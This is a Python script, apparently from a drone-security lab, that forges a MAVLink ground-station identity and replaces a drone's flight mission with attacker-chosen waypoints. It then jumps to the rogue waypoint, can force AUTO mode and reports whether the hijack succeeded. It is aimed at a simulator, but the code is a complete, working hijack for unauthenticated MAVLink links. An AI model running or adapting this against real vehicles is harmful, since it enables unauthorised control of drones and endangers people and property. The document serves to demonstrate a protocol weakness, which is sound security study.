#!/usr/bin/env python3
"""Attack 3 - Mission tampering (fly a route nobody authorised).

Threat: integrity of the stored flight plan. The mission protocol has no
authentication, so the attacker - posing as the GCS (sysid 255/190) - runs the
normal MISSION_COUNT / MISSION_ITEM_INT upload handshake and *replaces* the
vehicle's mission with its own waypoints. If the vehicle is flying in AUTO it
re-targets to the attacker's waypoint; we then kick it with MISSION_SET_CURRENT
and (optionally) force AUTO so it starts immediately.

The injected plan here sends the drone on a straight run to a point well outside
the authorised 60 m box (default: 250 m east, then a loiter), so the sniffed
path clearly peels away from the square.

Proof of effect: the vehicle returns MISSION_ACK=ACCEPTED, then MISSION_CURRENT
advances onto the injected item and GLOBAL_POSITION_INT shows it heading to the
new coordinates. All of it is captured by the sniffer.

Run inside the attacker container (on linknet, can reach mcast:).
"""
import argparse
import math
import sys
import time

from pymavlink import mavutil

M = mavutil.mavlink
VEHICLE = 1
COPTER_MODES = {0: "STABILIZE", 3: "AUTO", 4: "GUIDED", 5: "LOITER", 6: "RTL", 9: "LAND"}


def log(msg):
    print(f"[attack3 {time.strftime('%H:%M:%S')}] {msg}", flush=True)


def offset(lat, lon, north_m, east_m):
    dlat = north_m / 6378137.0
    dlon = east_m / (6378137.0 * math.cos(math.radians(lat)))
    return lat + math.degrees(dlat), lon + math.degrees(dlon)


class SpoofedGCS:
    def __init__(self, conn="mcast:", sysid=255, compid=190):
        self.m = mavutil.mavlink_connection(conn, source_system=sysid,
                                            source_component=compid,
                                            dialect="ardupilotmega")

    def heartbeat(self):
        self.m.mav.heartbeat_send(M.MAV_TYPE_GCS, M.MAV_AUTOPILOT_INVALID, 0, 0, 0)

    def recv(self, types=None, timeout=1.0):
        end = time.time() + timeout
        while time.time() < end:
            msg = self.m.recv_match(type=types, blocking=True,
                                    timeout=max(0.05, end - time.time()))
            if msg is None:
                return None
            if msg.get_srcSystem() == VEHICLE and msg.get_type() != "BAD_DATA":
                return msg
        return None

    def wait_position(self, timeout=120):
        end = time.time() + timeout
        while time.time() < end:
            self.heartbeat()
            p = self.recv("GLOBAL_POSITION_INT", timeout=1)
            if p and p.lat:
                return p.lat / 1e7, p.lon / 1e7, p.relative_alt / 1000
        return None

    def upload_mission(self, items, timeout=20):
        """items: list of (cmd, lat, lon, alt). Standard GCS upload handshake."""
        self.m.mav.mission_count_send(VEHICLE, 1, len(items), M.MAV_MISSION_TYPE_MISSION)
        end = time.time() + timeout
        while time.time() < end:
            msg = self.recv(["MISSION_REQUEST_INT", "MISSION_REQUEST", "MISSION_ACK"],
                            timeout=2)
            if msg is None:
                self.heartbeat()
                continue
            if msg.get_type() == "MISSION_ACK":
                return msg.type
            cmd, lat, lon, alt = items[msg.seq]
            self.m.mav.mission_item_int_send(
                VEHICLE, 1, msg.seq, M.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT, cmd,
                0, 1, 0, 0, 0, 0, int(lat * 1e7), int(lon * 1e7), alt,
                M.MAV_MISSION_TYPE_MISSION)
        return None

    def set_current(self, seq):
        self.m.mav.mission_set_current_send(VEHICLE, 1, seq)

    def set_mode(self, name):
        self.m.mav.command_long_send(VEHICLE, 1, M.MAV_CMD_DO_SET_MODE, 0,
                                     M.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
                                     {v: k for k, v in COPTER_MODES.items()}[name],
                                     0, 0, 0, 0, 0)


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--conn", default="mcast:")
    ap.add_argument("--north", type=float, default=0.0, help="injected WP north offset (m)")
    ap.add_argument("--east", type=float, default=250.0, help="injected WP east offset (m)")
    ap.add_argument("--alt", type=float, default=30.0, help="injected WP altitude (m)")
    ap.add_argument("--force-auto", action="store_true",
                    help="also force AUTO so the hijacked plan starts immediately")
    ap.add_argument("--settle", type=int, default=30)
    a = ap.parse_args()

    g = SpoofedGCS(a.conn)
    g.heartbeat()
    log("joined the link as GCS sysid 255 / compid 190 (forged)")
    if not g.recv("HEARTBEAT", timeout=30):
        sys.exit("no vehicle heartbeat - is SITL up?")

    home = g.wait_position()
    if not home:
        sys.exit("no position fix from the vehicle")
    hlat, hlon, _ = home
    log(f"recovered vehicle position {hlat:.6f},{hlon:.6f}")

    tlat, tlon = offset(hlat, hlon, a.north, a.east)
    log(f"injected target: {a.north:.0f} m N / {a.east:.0f} m E -> {tlat:.6f},{tlon:.6f} @ {a.alt:.0f} m")

    # A minimal hijack plan: home slot, then our rogue waypoint, then loiter there.
    items = [
        (M.MAV_CMD_NAV_WAYPOINT, hlat, hlon, 0),        # seq 0 = home slot
        (M.MAV_CMD_NAV_WAYPOINT, tlat, tlon, a.alt),    # seq 1 = rogue waypoint
        (M.MAV_CMD_NAV_LOITER_UNLIM, tlat, tlon, a.alt),  # seq 2 = sit there
    ]
    log("INJECT: overwriting the mission (MISSION_COUNT + MISSION_ITEM_INT) ...")
    res = g.upload_mission(items)
    log(f"vehicle MISSION_ACK: {'ACCEPTED' if res == 0 else res}")
    if res != 0:
        sys.exit("mission upload was not accepted")

    g.set_current(1)                 # jump straight to the rogue waypoint
    if a.force_auto:
        g.set_mode("AUTO")
        log("forced AUTO to start the hijacked plan")

    log(f"watching the vehicle re-target for {a.settle}s ...")
    end = time.time() + a.settle
    start_d = None
    last_cur = None
    while time.time() < end:
        g.heartbeat()
        cur = g.recv("MISSION_CURRENT", timeout=1)
        if cur and cur.seq != last_cur:
            last_cur = cur.seq
            log(f"  MISSION_CURRENT -> seq {cur.seq}")
        pos = g.recv("GLOBAL_POSITION_INT", timeout=1)
        if pos and pos.lat:
            de = math.radians(pos.lon / 1e7 - tlon) * 6378137 * math.cos(math.radians(tlat))
            dn = math.radians(pos.lat / 1e7 - tlat) * 6378137
            d = (de ** 2 + dn ** 2) ** .5
            start_d = d if start_d is None else start_d
            log(f"  pos {pos.lat/1e7:.6f},{pos.lon/1e7:.6f}  alt {pos.relative_alt/1000:.0f} m  "
                f"dist-to-rogue-WP {d:.0f} m")

    closing = start_d is not None and d < start_d - 5
    log("RESULT: " + ("SUCCESS - vehicle is flying toward the attacker's waypoint"
                      if closing else "uploaded; re-target not clearly observed (check AUTO/timing)"))
    sys.exit(0 if res == 0 else 2)


if __name__ == "__main__":
    main()
